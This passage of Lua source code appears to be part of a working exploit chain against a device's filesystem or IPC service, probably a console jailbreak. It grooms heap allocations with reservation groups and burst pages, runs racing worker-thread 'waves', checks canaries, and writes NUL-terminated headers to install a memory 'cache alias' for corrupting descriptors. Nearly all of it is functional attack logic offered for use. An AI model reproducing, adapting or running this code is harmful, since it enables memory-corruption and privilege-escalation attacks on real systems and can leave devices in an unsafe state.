            elseif profile == "abort-hole-control" then
                if wres.abortHoleControl then next_profile = "extent-absent" end
            elseif profile == "extent-absent" then
                next_profile = "extent-present"
            elseif profile == "extent-present" then
                if wres.extentQualified then next_profile = "negative" end
            elseif profile == "negative" then
                if wres.negativeControl then next_profile = "positive" end
            elseif profile == "positive" then
                if wres.canaryRedirect then state.canaryQualified = true
                elseif not wres.triggerAborted and wres.shape < 10 then
                    state.workerStateSafe = false; break
                end
            end
        end

        state.waveLoopMs = rt.now_ms() - t_loop0
        log(str_format("T2 CAMPAIGN total_ms=%d waves=%d canary=%s",
            state.waveLoopMs, state.wavesStarted, tostring(state.canaryQualified)))
        if not state.canaryQualified then
            FS.retune_wave_schedule(state, config, log)
        end

        state.dirtyWriteBuf = dirty_write_buf
        state.dirtyWritePkt = dirty_write_pkt
        return state
    end

    function M.prepare_and_install_alias(rt, fs, setup, config, campaign_state, log_fn, should_stop)
        local function log(msg) if log_fn then log_fn(msg) end end
        local t_alias0 = rt.now_ms()
        if not campaign_state.canaryQualified or not campaign_state.workerStateSafe then
            return {ok = false, aliasInstalled = false, failureReason = "canary-not-qualified"}
        end

        local control_buf = rt.alloc_page(config.CONTROL_SIZE + 0x1000)
        rt.memset(control_buf, 0xA5, config.CONTROL_SIZE)
        local c_read = fs.ipc_storage_read(setup.handles.storageHandle, 0, config.CONTROL_SIZE, control_buf)
        if c_read.error ~= 0 then
            return {ok = false, aliasInstalled = false, failureReason = "control-read-failed"}
        end
        local control_hex = P.hex(rt.rd(control_buf, 16))

        -- Reserve the 59-object group BEFORE opening candidate_handle so candidate_handle
        -- reuses the exact 0x5A0 canary slot above the reservation gap (probe-reserved-gap-seedsow.cjs:1144-1155)
        local init_group = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59)
        if not init_group.ok then
            return {ok = false, aliasInstalled = false, failureReason = "candidate-reserve-group-failed"}
        end

        local before_cand = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
        local candidate_handle = fs.open_content_storage(setup.handles.rootSession)
        if candidate_handle == 0 then
            fs.close_reservation_group(init_group, true, setup.pktBuf)
            return {ok = false, aliasInstalled = false, failureReason = "candidate-open-failed"}
        end
        setup.handles.candidateHandle = candidate_handle

        local prime_buf = rt.alloc_page(0x1000)
        rt.memset(prime_buf, 0xA5, 16)
        local p_read = fs.ipc_storage_read(candidate_handle, 0, 16, prime_buf)
        local prime_hex = (p_read.error == 0) and P.hex(rt.rd(prime_buf, 16)) or ""
        local after_cand = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
        -- Phase 2.5 (_G.S2_REGIME_GATE): reference candidateOpenCounters (log-only)
        if config.REGIME_GATE == true then
            campaign_state.regimeCandidateOpen = {before = before_cand, after = after_cand}
        end
        local alloc_cost = (before_cand and after_cand) and (before_cand[6] - after_cand[6]) or (config.PINNING_ALLOCATION_BYTES or 7440)
        if init_group.before and init_group.held then
            init_group.before[6] = init_group.before[6] - alloc_cost
            init_group.held[6]   = init_group.held[6] - alloc_cost
        end

        if prime_hex ~= control_hex then
            fs.close_reservation_group(init_group, true, setup.pktBuf)
            return {
                ok = false,
                aliasInstalled = false,
                candidateHandle = candidate_handle,
                primeHex = prime_hex,
                aliasControlHex = "",
                failureReason = "candidate-prime-mismatch"
            }
        end
        log(str_format("BASELINE: OK candidate=0x%x alloc=%dB", candidate_handle, alloc_cost))
        log(str_format("T2 ALIAS baseline_ms=%d", rt.now_ms() - t_alias0))

        -- Phase 2.3 (_G.S2_DET_WAVE + DET_SHOT): read the first bucket's alias control
        -- now (reference aliasRead) and prime the readback baselines for slots
        -- 1..ALIAS_READBACK_SLOTS-1 after the allocation counters (reference
        -- captureReadbackBaselines = 2 slots for a shot).
        local rb_ctx, rb_initial_off, rb_initial_hex = nil, nil, nil
        if config.DET_WAVE == true and config.DET_SHOT == true then
            local rb_buf = rt.alloc_page(0x1000)
            local before_rb = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
            rt.memset(rb_buf, 0xA5, 16)
            local ar = fs.ipc_storage_read(setup.handles.storageHandle, config.ALIAS_OFFSET, 16, rb_buf)
            local a_hex0 = (ar.error == 0) and P.hex(rt.rd(rb_buf, 16)) or ""
            local cap = M.capture_readback_baselines(rt, fs, candidate_handle, config, a_hex0, rb_buf)
            local after_rb = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
            -- Phase 2.5 (_G.S2_REGIME_GATE): reference baselinesOpenCounters (log-only)
            if config.REGIME_GATE == true then
                campaign_state.regimeBaselinesOpen = {before = before_rb, after = after_rb}
            end
            local rb_cost = (before_rb and after_rb) and (before_rb[6] - after_rb[6]) or 0
            if rb_cost > 0 and init_group.before and init_group.held then
                init_group.before[6] = init_group.before[6] - rb_cost
                init_group.held[6]   = init_group.held[6] - rb_cost
            end
            rb_ctx = {aliasControlHex = a_hex0, primeHex = prime_hex, baselines = cap.baselines,
                slots = cap.slots, buf = rb_buf}
            rb_initial_off = config.ALIAS_OFFSET
            rb_initial_hex = a_hex0
            log(str_format("READBACK: slots=%d aliasControl=%s slot1=%s charge=%d",
                cap.slots, tostring(a_hex0), tostring(cap.baselines[1]), rb_cost))
        end

        -- Phase 2.2 (_G.S2_DET_WAVE): hold CLASS_PAGE_BURST_PAGES class-2 burst pages
        -- (cmd 400 x 128 objects = 0x1000 each) through copy, discovery and promotion
        -- (ALIAS-46: releasing early would move the descriptor array by 0x1000).
        local burst_target = 0
        local held_bursts = {}
        if config.DET_WAVE == true then
            burst_target = config.CLASS_PAGE_BURST_PAGES or 0
            local before_burst = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
            local aligned = M.align_held_class_page_bursts(rt, fs, setup, config, held_bursts,
                burst_target, "copy-class-page-", log)
            local after_burst = fs.read_allocation_counters(setup.handles.rootSession, setup.pktBuf)
            held_bursts = aligned.held or {}
            if aligned.ok ~= true then
                M.release_class_page_bursts(rt, fs, held_bursts, setup.pktBuf)
                held_bursts = {}
                fs.close_reservation_group(init_group, true, setup.pktBuf)
                return {
                    ok = false,
                    aliasInstalled = false,
                    candidateHandle = candidate_handle,
                    primeHex = prime_hex,
                    aliasControlHex = "",
                    failureReason = "class-page-" .. tostring(aligned.error),
                    workerStateSafe = campaign_state.workerStateSafe,
                }
            end
            campaign_state.classPageBursts = {bursts = held_bursts, pktBuf = setup.pktBuf}
            campaign_state.classPageBurstTarget = burst_target
            -- pendingGroup.before/held were read before candidate + bursts; shift them the
            -- same way as alloc_cost so the first copy wave's restored/pre-release gates
            -- compare against the heap state at the start of that wave. Phase 2.4: use the
            -- measured counter drop across the align (burst pages AND the burst session's
            -- own allocation), not just the object charge; 2.3 left the 448 B session cost
            -- unaccounted and step 1 wave 1 failed restored silently.
            local burst_cost = M.burst_charge_delta(before_burst, after_burst, aligned.charged_total)
            if burst_cost > 0 and init_group.before and init_group.held then
                init_group.before[6] = init_group.before[6] - burst_cost
                init_group.held[6]   = init_group.held[6] - burst_cost
            end
            log(str_format("CLASS PAGE: charge_delta=%d aligned_charge=%d",
                burst_cost, aligned.charged_total or 0))
        end

        -- Safe only when all 7 nul_writes steps succeeded (dirty == 0 at +0x11)
        local function restore_clean_alias()
            if fs.ipc_storage_invalidate(candidate_handle, 0, config.STORAGE_SIZE or 0x40000000) ~= 0 then
                return false
            end
            rt.memset(prime_buf, 0xA5, 16)
            local rr = fs.ipc_storage_read(candidate_handle, 0, 16, prime_buf)
            return rr.error == 0 and P.hex(rt.rd(prime_buf, 16)) == prime_hex
        end

        local alias_buf       = rt.alloc_page(0x1000)
        local alias_installed = false
        local needs_retire    = false
        local total_waves     = 0
        local alias_ctrl_hex  = ""
        local last_copy_res   = nil
        campaign_state.pendingGroup = init_group

        -- Phase 2.5 (_G.S2_REGIME_GATE): reference aliasEntryState (cmd 1009 at alias
        -- entry, log-only observation for the REGIME: line).
        if config.REGIME_GATE == true then
            campaign_state.regimeAliasEntry = fs.read_allocation_counters(
                setup.handles.rootSession, setup.pktBuf)
        end

        local buckets = config.ALIAS_BUCKETS or {config.ALIAS_OFFSET}
        local tried = 0
        for _, off in ipairs(buckets) do
            if should_stop and should_stop() then break end
            if (off + config.CACHE_READ_SIZE) <= (config.STORAGE_SIZE or 0x40000000) then
                local a_hex
                if rb_ctx and off == rb_initial_off then
                    a_hex = rb_initial_hex or ""
                else
                    rt.memset(alias_buf, 0xA5, 16)
                    local a_read = fs.ipc_storage_read(setup.handles.storageHandle, off, 16, alias_buf)
                    a_hex = (a_read.error == 0) and P.hex(rt.rd(alias_buf, 16)) or ""
                end
                if a_hex ~= "" and a_hex ~= control_hex then
                    tried = tried + 1
                    M.set_alias_offset(config, off)
                    alias_ctrl_hex = a_hex
                    needs_retire = true
                    local t_b0 = rt.now_ms()
                    local copy_res = M.install_address_header(rt, fs, setup, config, campaign_state,
                        config.CACHE_ALIAS_PREFIX, "cache-alias", log_fn, should_stop)
                    last_copy_res = copy_res
                    local install_ms = rt.now_ms() - t_b0
                    total_waves = total_waves + (copy_res.wavesTotal or 0)
                    log(str_format("T2 ALIAS bucket=0x%x install_ms=%d waves=%d ok=%s",
                        off, install_ms, copy_res.wavesTotal or 0, tostring(copy_res.ok)))
                    if not copy_res.ok or not campaign_state.workerStateSafe then
                        -- Partial header overwrite: do NOT call OperateRange(Invalidate); let cleanup retire via waves
                        break
                    end
                    if rb_ctx then
                        -- Phase 2.3: readback verdict decides hit / short / cross / unreadable.
                        local rb = M.inspect_candidate_cache_alias(rt, fs, candidate_handle, config, {
                            aliasControlHex = a_hex, primeHex = prime_hex,
                            baselines = rb_ctx.baselines, buf = rb_ctx.buf})
                        local verdict = shot_verdict_of(rb)
                        log(str_format("SHOT VERDICT: rung=%d aim=0x%x payload=0x%x guards=%d burst=%d verdict=%s %s",
                            config.SHOT_RUNG or 0, config.MARKER_OFFSET or 0,
                            config.PAYLOAD_BYTES or 0, #(config.GUARD_ROLES or {}),
                            config.CLASS_PAGE_BURST_PAGES or 0, verdict, M.format_readback(rb)))
                        campaign_state.shotReadback = rb
                        campaign_state.shotVerdict = verdict
                        if verdict == "hit" then
                            alias_installed = true
                            break
                        elseif verdict == "short" then
                            if restore_clean_alias() then
                                needs_retire = false
                                log("SHOT: short miss; candidate cache restored clean")
                            end
                            break
                        else
                            -- cross / unreadable: the copy may have landed on another
                            -- descriptor; stop the session (hard reboot required).
                            campaign_state.detStopUnsafe = true
                            log("SHOT: verdict " .. verdict .. " — stopping the session; hard reboot required")
                            break
                        end
                    end
                    rt.memset(alias_buf, 0xA5, 16)
                    local v_read = fs.ipc_storage_read(candidate_handle, off, 16, alias_buf)
                    local obs_hex = (v_read.error == 0) and P.hex(rt.rd(alias_buf, 16)) or ""
                    if obs_hex == prime_hex then
                        alias_installed = true
                        break
                    end
                    if tried >= 3 or not restore_clean_alias() then
                        break
                    end
                    needs_retire = false
                    log(str_format("ALIAS: bucket 0x%x missed, rotating...", off))
                end
            end
        end

        -- Phase 2.5 (_G.S2_REGIME_GATE): reference copyEndState (cmd 1009 after the
        -- copy phase, log-only observation for the REGIME: line).
        if config.REGIME_GATE == true then
            campaign_state.regimeCopyEnd = fs.read_allocation_counters(
                setup.handles.rootSession, setup.pktBuf)
        end

        if campaign_state.pendingGroup then
            fs.close_reservation_group(campaign_state.pendingGroup, true, setup.pktBuf)
            campaign_state.pendingGroup = nil
        end

        local stopped = (should_stop and should_stop()) and true or false
        local hold_bursts = alias_installed and campaign_state.workerStateSafe and not stopped
        local held_pages = 0
        if campaign_state.classPageBursts then
            if hold_bursts then
                held_pages = #campaign_state.classPageBursts.bursts
                log(str_format("CLASS PAGE: %d page(s) held through discovery and promotion (target=%d)",
                    held_pages, campaign_state.classPageBurstTarget or 0))
            else
                local rel = M.release_class_page_bursts(rt, fs,
                    campaign_state.classPageBursts.bursts, setup.pktBuf)
                local tx_hex = {}
                for i = 1, #(rel.transports or {}) do
                    tx_hex[i] = str_format("0x%x", rel.transports[i])
                end
                log(str_format("CLASS PAGE: %d held page(s) released after copy phase (transports=[%s])",
                    rel.released, table.concat(tx_hex, ",")))
                campaign_state.classPageBursts = nil
            end
        end

        log(str_format("ALIAS: %s offset=0x%x (%d waves)",
            alias_installed and "OK" or "FAIL", config.ALIAS_OFFSET, total_waves))
        log(str_format("T2 ALIAS total_ms=%d tried=%d", rt.now_ms() - t_alias0, tried))
        return {
            ok                              = true,
            aliasInstalled                  = alias_installed,
            candidateHandle                 = candidate_handle,
            primeHex                        = prime_hex,
            aliasControlHex                 = alias_ctrl_hex,
            candidateCacheNeedsRetirement   = needs_retire,
            workerStateSafe                 = campaign_state.workerStateSafe,
            copyWavesTotal                  = total_waves,
            heldBursts                      = hold_bursts and campaign_state.classPageBursts
                and campaign_state.classPageBursts.bursts or {},
            classPageBurstTarget            = burst_target,
            classPageHeldPages              = held_pages,
            shotVerdict                     = campaign_state.shotVerdict,
            shotReadback                    = campaign_state.shotReadback,
            copyStepsCompleted              = (last_copy_res and last_copy_res.stepsCompleted) or 0,
            copyStepsExpected               = (last_copy_res and last_copy_res.stepsExpected) or 0,
            doseWaves                       = (last_copy_res and last_copy_res.doseWaves) or 0,
            doseFullWaves                   = (last_copy_res and last_copy_res.doseFullWaves) or 0,
            canaryFlipWaves                 = (last_copy_res and last_copy_res.canaryFlipWaves) or 0,
            canaryTypeFlipWaves             = (last_copy_res and last_copy_res.canaryTypeFlipWaves) or 0,
            canaryReadFailWaves             = (last_copy_res and last_copy_res.canaryReadFailWaves) or 0,
            copyFailureReason               = last_copy_res and last_copy_res.failureReason or nil,
        }
    end

    -- Shared NUL-terminated header installer used by alias, bucket-period, metadata pages, and retirement
    function M.install_address_header(rt, fs, setup, config, campaign_state, desired_bytes, stage_name, log_fn, should_stop, copies)
        local function log(msg) if log_fn then log_fn(msg) end end
        if campaign_state and campaign_state.copyCommitUnconfirmed == true then
            return {ok = false, wavesTotal = 0, stepsExpected = 0, stepsCompleted = 0,
                failureReason = "commit-not-confirmed-latched"}
        end
        copies = copies or config.COPY_BATCHES or 1
        log(str_format("%s START desired=%s activeReadOffset=%s alias=0x%x",
            stage_name, P.hex(P.bytes_to_str(desired_bytes)),
            tostring(campaign_state and campaign_state.activeReadOffset or "n/a"),
            config.ALIAS_OFFSET or 0))
        local padded = {}
        for i = 1, #desired_bytes do padded[i] = desired_bytes[i] end
        if #padded == 0 or padded[#padded] ~= 0 then
            padded[#padded + 1] = 0
        end

        local ok_plan, steps = pcall(FS.nul_writes, padded)
        if not ok_plan or not steps or #steps == 0 then
            return {ok = false, wavesTotal = 0, stepsExpected = 0, stepsCompleted = 0,
                doseWaves = 0, doseFullWaves = 0, canaryFlipWaves = 0, canaryTypeFlipWaves = 0,
                canaryReadFailWaves = 0, failureReason = "nul-writes-plan-failed"}
        end

        local waves_total = 0
        local det_shot = (config.DET_SHOT == true)
        local expected_workers = det_shot and #(config.WORKER_IDS or {}) or 13
        local max_step_attempts = det_shot and (config.MAX_COPY_WAVES_PER_STEP or 3)
            or config.MAX_COPY_ATTEMPTS
        if _G.S2_MAX_COPY_WAVES_PER_STEP ~= nil then
            local ov = math.floor(tonumber(_G.S2_MAX_COPY_WAVES_PER_STEP) or 0)
            if ov >= 1 and ov <= 20 then max_step_attempts = ov end
        end
        -- Phase 2.4: per-attempt proof counters (reference aliasStepsCompleted /
        -- doseWaves / doseFullWaves / canary counters). Returned on every path.
        local counters = M.new_copy_counters()
        counters.stepsExpected = #steps
        local function finish(ok, reason)
            return {
                ok = ok,
                wavesTotal = waves_total,
                stepsExpected = counters.stepsExpected,
                stepsCompleted = counters.stepsCompleted,
                doseWaves = counters.doseWaves,
                doseFullWaves = counters.doseFullWaves,
                canaryFlipWaves = counters.canaryFlipWaves,
                canaryTypeFlipWaves = counters.canaryTypeFlipWaves,
                canaryReadFailWaves = counters.canaryReadFailWaves,
                failureReason = reason,
            }
        end
        for step_idx = 1, #steps do
            if should_stop and should_stop() then return finish(false, "stopped") end
            local step = steps[step_idx]
            local step_attempts = 0
            local t_step0 = rt.now_ms()

            for _ = 1, copies do
                local confirmed = false
                for _ = 1, max_step_attempts do
                    if should_stop and should_stop() then break end
                    step_attempts = step_attempts + 1
                    waves_total   = waves_total + 1
                    local t_h0 = rt.now_ms()

                    if not fs.write_dirty_data(setup.handles.savedHandle, setup.dirtyFilePath,
                            config.DIRTY_FILE_SIZE, campaign_state.dirtyWriteBuf, campaign_state.dirtyWritePkt) then
                        return finish(false, "dirty-write-failed")
                    end
                    local t_h1 = rt.now_ms()

                    M.reset_wave_state(rt, setup)
                    if not M.configure_payload(rt, setup, config, step.bytes) then
                        log(str_format("  %s payload-config FAIL (aim=0x%x payload=0x%x)",
                            stage_name, config.MARKER_OFFSET or 0, config.PAYLOAD_BYTES or 0))
                        return finish(false, "payload-config")
                    end

                    local group = campaign_state.pendingGroup
                    if group then campaign_state.pendingGroup = nil
                    else group = fs.open_reservation_group(setup.handles.rootSession, setup.pktBuf, 59) end
                    if not group.ok then return finish(false, "reservation-failed") end
                    local t_h1b = rt.now_ms()

                    rt.wr(setup.REQ[10], P.domain_close_object(group.outer))
                    rt.wr_u32(setup.gates.groupSessionSlot, group.session)
                    rt.wr_u32(setup.gates.triggerHandleSlot, setup.handles.triggerHandle)
                    if campaign_state.pinFirstWaveQualified == false and campaign_state.pinHandle ~= 0 then
                        rt.close_handle(campaign_state.pinHandle)
                        campaign_state.pinHandle = 0
                        setup.handles.pinHandle = 0
                    end
                    local create_pin = (campaign_state.pinHandle == 0)
                        or (campaign_state.pinFirstWaveQualified == false)
                    rt.wr(setup.pinPkt, create_pin and setup.pinStr200 or setup.pinStr1009)

                    local wave = M.execute_wave(rt, setup)
                    if wave.created < expected_workers or wave.joined < expected_workers then
                        fs.close_reservation_group(group, true, setup.pktBuf)
                        campaign_state.workerStateSafe = wave.workerStateSafe
                        return finish(false, "worker-start-failed")
                    end
                    local t_h2 = rt.now_ms()

                    local wres = M.analyze_wave(rt, fs, setup, config, stage_name, wave, group, create_pin, campaign_state)
                    M.tally_copy_wave(counters, wres)
                    local t_h3 = rt.now_ms()
                    fs.close_reservation_group(group, not wres.releaseWasSent, setup.pktBuf)
                    local t_h4 = rt.now_ms()
                    -- Commit non-zero leaves dirty data outstanding: rewriting the
                    -- file for another wave pushes past the save dirty cap and can
                    -- poison the FS session until reboot (Civ-Autoloader 1.7.5+).
                    if wres.commitResult ~= nil and wres.commitResult ~= 0 then
                        log(str_format("  %s step %d wave=%d COMMIT NOT CONFIRMED (0x%x); stopping copy immediately instead of retrying",
                            stage_name, step_idx, step_attempts, wres.commitResult))
                        campaign_state.workerStateSafe = wave.workerStateSafe
                        campaign_state.copyCommitUnconfirmed = true
                        return finish(false, "commit-not-confirmed")
                    end
                    if det_shot then
                        log(str_format("%s step=%d wave=%d win=%s shape=%d/%d margin=%s preUsed=%s chg=[%s] rej=[%s] ms=%d(d=%d g=%d w=%d a=%d c=%d) xs=%s tc=0x%x dose=%d/%d mspan=%s",
                            stage_name, step_idx, step_attempts, tostring(wres.window), wres.shape,
                            wres.overlapCount or 0,
                            wres.marginUs and str_format("%.0fus", wres.marginUs) or "NA",
                            tostring(wres.preReleaseUsed),
                            table.concat(wres.changedPaths or {}, ","),
                            table.concat(wres.rejections or {}, ","),
                            t_h4 - t_h0, t_h1 - t_h0, t_h1b - t_h1, t_h2 - t_h1b, t_h3 - t_h2, t_h4 - t_h3,
                            (wave.timing and str_format("c=%d s20=%d s30=%d p=%d j=%d", wave.timing.create,
                                wave.timing.settle, wave.timing.sleep30, wave.timing.poll, wave.timing.join)) or "na",
                            wres.triggerCanonical or 0,
                            (wres.dose and wres.dose.chunks) or -1,
                            (wres.dose and wres.dose.expectedChunks) or -1,
                            tostring(wres.marginSpan)))
                    else
                        log(str_format("%s step=%d wave=%d win=%s shape=%d/10 margin=%s preUsed=%s chg=[%s] rej=[%s] ms=%d(d=%d g=%d w=%d a=%d c=%d) xs=%s",
                            stage_name, step_idx, step_attempts, tostring(wres.window), wres.shape,
                            wres.marginUs and str_format("%.0fus", wres.marginUs) or "NA",
                            tostring(wres.preReleaseUsed),
                            table.concat(wres.changedPaths or {}, ","),
                            table.concat(wres.rejections or {}, ","),
                            t_h4 - t_h0, t_h1 - t_h0, t_h1b - t_h1, t_h2 - t_h1b, t_h3 - t_h2, t_h4 - t_h3,
                            (wave.timing and str_format("c=%d s20=%d s30=%d p=%d j=%d", wave.timing.create,
                                wave.timing.settle, wave.timing.sleep30, wave.timing.poll, wave.timing.join)) or "na"))
                    end
                    if not wres.triggerAborted and wres.shape < (wres.overlapCount or 10) then
                        campaign_state.workerStateSafe = false
                        return finish(false, "worker-state-unsafe")
                    end

                    if M.wave_copy_accepted(config, wres) then
                        confirmed = true
                        break
                    end
                end
                if not confirmed then
                    log(str_format("  %s step %d/%d FAIL (%d waves)", stage_name, step_idx, #steps, step_attempts))
                    return finish(false, "copy-step-failed")
                end
            end
            counters.stepsCompleted = counters.stepsCompleted + 1
            log(str_format("T2H %s step=%d/%d ms=%d waves=%d",
                stage_name, step_idx, #steps, rt.now_ms() - t_step0, step_attempts))
        end

        return finish(true, nil)
    end
end

return W
